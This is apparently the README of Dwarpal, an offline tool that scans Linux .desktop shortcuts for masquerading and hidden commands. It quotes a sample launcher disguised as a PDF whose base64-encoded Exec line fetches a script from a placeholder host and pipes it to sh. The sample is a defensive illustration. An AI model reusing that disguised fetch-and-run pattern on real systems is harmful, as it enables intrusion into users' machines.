![Dwarpal. Know it before you open it.](docs/banner.png)

# Dwarpal (द्वारपाल)

Dwarpal is an offline gatekeeper for Linux desktops. It reads a file before you
open it, tells you what the file really does, and never runs it.

## The problem

On Linux, a shortcut (a `.desktop` file) can carry any name and any icon. So a
file can look like `Meeting_Notice.pdf` and really be this:

```ini
[Desktop Entry]
Name=Meeting_Notice.pdf
Icon=application-pdf
Exec=bash -c "echo Y3VybCAtcyBodHRw... | base64 -d | sh"
```

The `Exec` line downloads a script and runs it. Attackers have
[used this trick in real attacks](https://thehackernews.com/2025/10/apt36-targets-indian-government-with.html).

## Try it

You need Python 3.9 or newer. Nothing else.

```
python3 dwarpal.pyz scan examples/Meeting_Notice.pdf.desktop --outside
```

```
BLOCK  100  'examples/Meeting_Notice.pdf.desktop'  [launcher]
        +40 T1036.007  The file is a program shortcut but its name pretends to be a document.
             found in surface: 'Meeting_Notice.pdf'
        +35 T1027.010  A readable command was found hidden under one or more encodings.
             found in base64: 'curl -s hxxp://files[.]example/a.sh | sh'
        +35 T1204.002  It downloads something and then runs it.
             found in base64: '| sh'
        ...
```

The example is harmless: `files.example` is a reserved name that leads nowhere.
Add `--hindi` for the same reasons in Hindi.

## Turn on live protection

```
python3 dwarpal.pyz setup            # watches Downloads and Desktop, now and at every login
python3 dwarpal.pyz held             # what was stopped?
python3 dwarpal.pyz restore ID       # put a file back
python3 dwarpal.pyz setup --remove   # turn it off
```

It works for your own user account and needs no administrator rights.
Dangerous files are moved to `~/dwarpal/held`. Doubtful files stay in place and
you get a warning in Hindi and English.

## How it decides

![Five checks lead to ALLOW, REVIEW or BLOCK](docs/how-it-decides.png)

1. **Real type.** Works out what the file is from its content, not its name.
2. **Unwrap.** Undoes hiding tricks without running anything: base64, base32, hex,
   octal, ASCII85, gzip, bzip2, xz, zlib, reversal, rot13 and split variables.
3. **31 rules.** Each rule has a weight and a MITRE ATT&CK reference. The rules read
   the visible text and every hidden layer (`dwarpal/rules.py`).
4. **Trained model.** A small language model measures how unusual the command is. It
   learned from 4,892 normal shortcuts and never saw an attack (`dwarpal/model.py`).
   Firefox scores 3 bits, the example above scores 101, and the limit is 40.
5. **Plain check.** For a file from outside: does this shortcut do anything more than
   start an installed program? If so, it is reported (`dwarpal/plain.py`).

The weights are added up. 60 or more is BLOCK, 30 or more is REVIEW. A file that
cannot be opened is REVIEW, never ALLOW.

## How it was tested

Each round used new simulated tricks. The misses showed what to fix next.

| Round | Version tested | Caught |
| --- | --- | --- |
| 1 | 0.1 | 15 of 24 |
| 2 | 0.2 | 12 of 24 |
| 3 | 0.2, with the plain check | 15 of 22 |
| 4 | 0.3, with the trained model | 21 of 24 |

In round 4 the rules alone caught 4, rules and model 13, and all checks 21.
On 1,531 real shortcuts that were not used in training, all checks together warned on 40, about 3 in 100.
The recorded output is in `results/`, including the failures. Its file names start
at round 2, because round 1 there was the development set.

```
python3 -m pytest
```

## More commands

```
python3 dwarpal.pyz scan ~/Downloads --outside       # files, folders, zip and tar archives
python3 dwarpal.pyz scan mail.zip --hindi --html report.html --stix share.json
python3 dwarpal.pyz audit                            # what starts by itself on this computer?
python3 dwarpal.pyz audit --root /mnt/disk           # the same, on a mounted disk image
python3 dwarpal.pyz gate /media/usb ./clean --held ./held --log transfer.jsonl --key secret.key
python3 dwarpal.pyz verify-log transfer.jsonl --key secret.key
```

Exit codes: 0 nothing found, 1 needs a manual check, 2 dangerous.

`gate` lets only PDFs, images, text, macro-free Office files and archives of those
cross. Programs, scripts and shortcuts are always held. Keep the key away from the
gate machine's normal user account.

## Limits

- It has not been tested on real malware. The test attacks are harmless imitations.
- New tricks will get past it. Anyone can read the rules and design around them.
- "No threat found" does not mean safe. A plain Linux program is identified, not analysed.
- PDF and Office checks are shallow. Exploits inside a document are not detected.
- Custom encryption is reported, not decoded.

## Credits

Built by the project owner, who set the idea, the goals and the decisions. The
code, tests and documents were written and debugged with an AI assistant, Claude.

This is an independent project. No government body made, approved or uses it.

## Licence

GPL-3.0-or-later. See `LICENSE`.
